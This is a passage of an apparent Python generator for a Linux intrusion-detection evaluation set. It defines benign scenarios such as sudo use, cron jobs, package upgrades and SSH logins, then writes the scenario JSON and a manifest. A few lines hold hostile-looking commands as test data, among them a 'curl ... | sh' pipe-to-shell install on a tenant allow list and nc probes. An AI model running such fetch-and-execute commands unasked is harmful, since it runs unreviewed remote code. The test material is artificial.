    b.add_to_group("web-1", "bob", "www-data")
    return benign(["R06"])


@scenario("ben-013-dpkg-updates-sudoers", "Package upgrade rewrites /etc/sudoers",
          "The sudo package upgrade writes /etc/sudoers through dpkg (auditd).",
          ["auditd", "packages"])
def _(b: Builder) -> Labels:
    b.file_write("web-1", "alice", "/usr/bin/dpkg", "/etc/sudoers", "bastion_sudoers",
                 nametype="NORMAL")  # fmt: skip
    return benign(["R06"])


@scenario("ben-014-new-user-first-key-logins", "New colleague's first key logins",
          "A new account logs in with two different keys in its first days.", ["ssh-keys"])
def _(b: Builder) -> Labels:
    b.history_logins("web-1", "carol", "198.51.100", 2, key=KEY_ALICE)
    b.at(0 * M)
    b.ssh_ok("web-1", "carol", "198.51.100.30", key=KEY_DEPLOY)
    return benign(["R07", "R04"])


@scenario("ben-015-routine-sudo", "Routine sudo administration",
          "apt update, service restarts and reading logs with sudo.", ["privilege"])
def _(b: Builder) -> Labels:
    for cmd in ("/usr/bin/apt update", "/usr/bin/systemctl restart nginx",
                "/usr/bin/journalctl -u nginx --since today", "/usr/bin/tail -n 50 /var/log/syslog",
                "/bin/bash -c echo ok > /tmp/health"):  # fmt: skip
        b.sudo("web-1", "alice", cmd)
        b.wait(40 * S)
    return benign(["R08", "R10", "R12"])


@scenario("ben-016-single-sudo-typo", "One sudo typo, then success",
          "bob mistypes his sudo password once and then succeeds.", ["privilege"])
def _(b: Builder) -> Labels:
    b.sudo_fail("web-1", "bob", 1, "/usr/bin/systemctl reload nginx")
    b.wait(5 * S)
    b.sudo("web-1", "bob", "/usr/bin/systemctl reload nginx")
    b.su("web-1", "bob", "root", ok=True)
    return benign(["R08"])


@scenario("ben-017-admin-root-shell-tuned", "Admin opens a root shell (allowed)",
          "alice routinely works in a root shell; the tenant allows it.",
          ["privilege", "tuned"],
          tenant_config={"rules": {"R08": {"allow_shell_users": ["alice"]}}})
def _(b: Builder) -> Labels:
    b.sudo("web-1", "alice", "/usr/bin/bash")
    b.wait(30 * M)
    b.sudo("web-1", "alice", "/usr/bin/su -")
    return benign(["R08"])


@scenario("ben-018-cron-jobs-running", "Scheduled cron jobs and crontab listing",
          "Backups and certbot run from cron; an admin lists crontabs.", ["persistence"])
def _(b: Builder) -> Labels:
    for _ in range(4):
        b.cron_run("web-1", "root", "/usr/local/bin/backup.sh --quiet")
        b.cron_run("web-1", "root", "test -x /usr/bin/certbot && certbot -q renew")
        b.wait(30 * M)
    b.crontab("web-1", "alice", "alice", op="LIST")
    return benign(["R09", "R12"])


@scenario("ben-019-new-server-starts-services", "New server starts its services",
          "In its first days a new server starts many services for the first time.",
          ["persistence", "new-server"])
def _(b: Builder) -> Labels:
    b.at(-2 * D)
    for u in ("nginx.service", "postgresql.service", "redis-server.service", "app.service"):
        b.unit("web-1", "Started", u, u.split(".")[0])
    b.at(0 * M)
    b.unit("web-1", "Started", "app-worker.service", "app worker")
    return benign(["R09"])


@scenario("ben-020-established-server-restarts", "Known services and timers restart",
          "An established server restarts its usual services and transient units.",
          ["persistence"])
def _(b: Builder) -> Labels:
    b.history_units("web-1", 12)
    b.at(0 * M)
    b.unit("web-1", "Stopped", "nginx.service", "nginx")
    b.unit("web-1", "Started", "nginx.service", "nginx")
    for u in ("session-42.scope", "apt-daily.service", "man-db.service", "user@1000.service",
              "logrotate.service", "systemd-tmpfiles-clean.service"):  # fmt: skip
        b.unit("web-1", "Started", u, "transient")
    return benign(["R09", "R10"])


@scenario("ben-021-dpkg-writes-unit-file", "Package upgrade writes a unit file",
          "dpkg writes /etc/systemd/system/nginx.service.d during an upgrade (auditd).",
          ["auditd", "packages"])
def _(b: Builder) -> Labels:
    b.file_write("web-1", "alice", "/usr/bin/dpkg",
                 "/etc/systemd/system/multi-user.target.wants/nginx.service",
                 "bastion_persistence")  # fmt: skip
    return benign(["R09"])


@scenario("ben-022-reading-logs", "Admins read and follow logs",
          "tail, less and journalctl over /var/log, audited as exec.", ["auditd", "evasion"])
def _(b: Builder) -> Labels:
    for argv in (["tail", "-f", "/var/log/syslog"], ["less", "/var/log/auth.log"],
                 ["journalctl", "-u", "ssh"], ["auditctl", "-l"]):  # fmt: skip
        b.exec_("web-1", "alice", f"/usr/bin/{argv[0]}", argv, root=True)
        b.wait(20 * S)
    return benign(["R10", "R12"])


@scenario("ben-023-web-server-restart", "nginx stopped and started",
          "A config change restarts nginx (not a logging service).", ["evasion"])
def _(b: Builder) -> Labels:
    b.unit("web-1", "Stopped", "nginx.service", "nginx")
    b.unit("web-1", "Started", "nginx.service", "nginx")
    return benign(["R10"])


@scenario("ben-024-reboot", "Planned reboot",
          "During a reboot rsyslog logs that it exits and starts again.",
          ["evasion", "known-fp"])
def _(b: Builder) -> Labels:
    b.rsyslog("web-1", stop=True)
    b.wait(70 * S)
    b.rsyslog("web-1", stop=False)
    return benign(["R10"], "Known false positive: R10 reports every rsyslog stop (medium).")


@scenario("ben-025-short-quiet-period", "Short quiet period below the threshold",
          "A quiet server sends nothing for ten minutes; the silence threshold is 15.",
          ["silence"])
def _(b: Builder) -> Labels:
    b.unit("web-1", "Started", "bastion-heartbeat.service", "heartbeat")
    b.wait(10 * M)
    b.silence_check("web-1")
    b.unit("web-1", "Started", "bastion-heartbeat.service", "heartbeat")
    return benign(["R10"])


@scenario("ben-026-unattended-upgrades", "Nightly unattended upgrades",
          "unattended-upgrades upgrades packages at 06:00 as every day.", ["packages"])
def _(b: Builder) -> Labels:
    b.history_packages("web-1")
    b.at(-4 * H)
    b.apt("web-1", "Upgrade", ["openssl", "libssl3", "curl"], user=None,
          cmd="/usr/bin/unattended-upgrade")  # fmt: skip
    return benign(["R11"])


@scenario("ben-027-maintenance-window-install", "Install during the usual maintenance hour",
          "alice installs htop at 06:00, when this server is always maintained.", ["packages"])
def _(b: Builder) -> Labels:
    b.history_packages("web-1")
    b.at(-4 * H + 10 * M)
    b.apt("web-1", "Install", ["htop"], user="alice")
    return benign(["R11"])


@scenario("ben-028-new-server-setup", "New server's initial setup",
          "A fresh server installs its stack on day one at an odd hour.",
          ["packages", "new-server"])
def _(b: Builder) -> Labels:
    b.at(-1 * D + 13 * H)
    b.apt("web-1", "Install", ["nginx", "postgresql-16", "redis-server"], user="alice")
    b.at(0 * M)
    b.apt("web-1", "Install", ["certbot"], user="alice")
    return benign(["R11"])


@scenario("ben-029-allowed-network-tools", "Security team installs nmap (allowed)",
          "The tenant allows nmap; tcpdump is not on the offensive list.",
          ["packages", "tuned"], tenant_config={"rules": {"R11": {"allow_packages": ["nmap"]}}})
def _(b: Builder) -> Labels:
    b.history_packages("web-1")
    b.at(-4 * H)
    b.apt("web-1", "Install", ["nmap", "tcpdump"], user="alice")
    return benign(["R11"])


@scenario("ben-030-vendor-installer-allowed", "Docker install script (allowed)",
          "The documented 'curl get.docker.com | sh' install, allowed per tenant.",
          ["execution", "tuned"],
          tenant_config={"rules": {"R12": {"ignore_commands": [
              "/usr/bin/sh -c curl -fsSL https://get.docker.com | sh"]}}})
def _(b: Builder) -> Labels:
    b.sudo("web-1", "alice", "/usr/bin/sh -c curl -fsSL https://get.docker.com | sh")
    return benign(["R12"])


@scenario("ben-031-go-build-in-tmp", "Go build runs a binary from /tmp",
          "go run compiles to /tmp/go-build* and executes it.", ["auditd", "execution"])
def _(b: Builder) -> Labels:
    exe = "/tmp/go-build2271/b001/exe/main"
    b.exec_("web-1", "alice", exe, [exe, "--port", "8080"])
    return benign(["R12"])


@scenario("ben-032-downloads-without-execution", "Downloads that are not executed",
          "A signing key and a tarball are downloaded with curl and wget.",
          ["auditd", "execution"])
def _(b: Builder) -> Labels:
    b.exec_("web-1", "alice", "/usr/bin/curl",
            ["curl", "-fsSL", "-o", "/usr/share/keyrings/pg.gpg", "https://apt.example/key.gpg"])
    b.exec_("web-1", "alice", "/usr/bin/wget", ["wget", "https://files.example/app-1.4.tar.gz"])
    b.exec_("web-1", "alice", "/usr/bin/nc", ["nc", "-z", "db-1", "5432"])
    b.exec_("web-1", "alice", "/usr/bin/python3", ["python3", "-m", "http.server", "8000"])
    return benign(["R12"])


@scenario("ben-033-internet-scanner-noise", "Internet scanners probe SSH",
          "Several addresses each try one account once; no single address repeats.", ["ssh"])
def _(b: Builder) -> Labels:
    for i in range(8):
        b.ssh_fail("web-1", f"203.0.113.{100 + i}", ("admin", "test", "root")[i % 3],
                   invalid=i % 3 != 2)  # fmt: skip
        b.wait(90 * S)
    return benign(["R01"])


@scenario("ben-034-ci-deploys", "CI deploys with its key many times a day",
          "deploy logs in from the CI address with its known key.", ["ssh-keys"])
def _(b: Builder) -> Labels:
    b.history_logins("web-1", "deploy", "192.0.2", 6, key=KEY_DEPLOY)
    b.at(0 * M)
    for _ in range(5):
        b.ssh_ok("web-1", "deploy", CI, key=KEY_DEPLOY)
        b.wait(12 * M)
    return benign(["R04", "R07"])


@scenario("ben-035-unlocked-then-login", "Account unlocked, then used",
          "bob returns from leave; IT unlocks him and he logs in.", ["ssh", "accounts"])
def _(b: Builder) -> Labels:
    b.at(-10 * D)
    b.lock("web-1", "bob")
    b.at(-1 * H)
    b.lock("web-1", "bob", unlock=True)
    b.at(0 * M)
    b.ssh_ok("web-1", "bob", OFFICE)
    return benign(["R03"])


@scenario("ben-036-two-servers-normal-day", "A normal working day on two servers",
          "Logins, sudo, package installs and cron on web-1 and db-1.",
          ["ssh", "privilege", "packages"], servers=("web-1", "db-1"))
def _(b: Builder) -> Labels:
    for srv in ("web-1", "db-1"):
        b.history_logins(srv, "alice", "198.51.100", 5, key=KEY_ALICE)
        b.history_packages(srv)
    b.at(-4 * H + 15 * M)
    b.apt("db-1", "Upgrade", ["postgresql-16"], user="alice")
    b.at(0 * M)
    for srv in ("web-1", "db-1"):
        b.ssh_ok(srv, "alice", "198.51.100.31", key=KEY_ALICE)
        b.sudo(srv, "alice", "/usr/bin/systemctl status nginx")
        b.cron_run(srv, "root", "/usr/local/bin/backup.sh --quiet")
    return benign(["R01", "R04", "R07", "R08", "R11", "R12"])


# =========================================================================================
def build() -> dict[str, str]:
    files: dict[str, str] = {}
    for make in SCENARIOS:
        data = make()
        Scenario.model_validate(data)  # never write an invalid scenario
        files[f"{data['id']}.json"] = json.dumps(data, indent=1, ensure_ascii=False) + "\n"
    ids = sorted(name.removesuffix(".json") for name in files)
    if len(ids) != len(set(ids)):
        raise SystemExit("duplicate scenario ids")
    digest = hashlib.sha256("".join(files[k] for k in sorted(files)).encode()).hexdigest()
    manifest = {
        "dataset_version": DATASET_VERSION,
        "schema_version": SCHEMA_VERSION,
        "generated_by": "eval/generate.py",
        "content_sha256": digest,
        "counts": {
            "attack": sum(i.startswith("atk") for i in ids),
            "benign": sum(i.startswith("ben") for i in ids),
        },
        "scenarios": ids,
    }
    files["manifest.json"] = json.dumps(manifest, indent=1) + "\n"
    files["scenario.schema.json"] = json.dumps(Scenario.model_json_schema(), indent=1) + "\n"
    return files


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--check", action="store_true", help="fail if files on disk differ")
    args = parser.parse_args()
    files = build()
    if args.check:
        stale = [n for n, c in files.items()
                 if not (OUT / n).exists() or (OUT / n).read_text(encoding="utf-8") != c]
        extra = [p.name for p in OUT.glob("*.json") if p.name not in files]
        if stale or extra:
            print(f"out of date: {sorted(stale + extra)}", file=sys.stderr)
            return 1
        print(f"{len(files) - 2} scenarios up to date")
        return 0
    OUT.mkdir(exist_ok=True)
    for p in OUT.glob("*.json"):
        if p.name not in files:
            p.unlink()
    for name, content in files.items():
        (OUT / name).write_text(content, encoding="utf-8")
    print(f"wrote {len(files) - 2} scenarios to {OUT}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
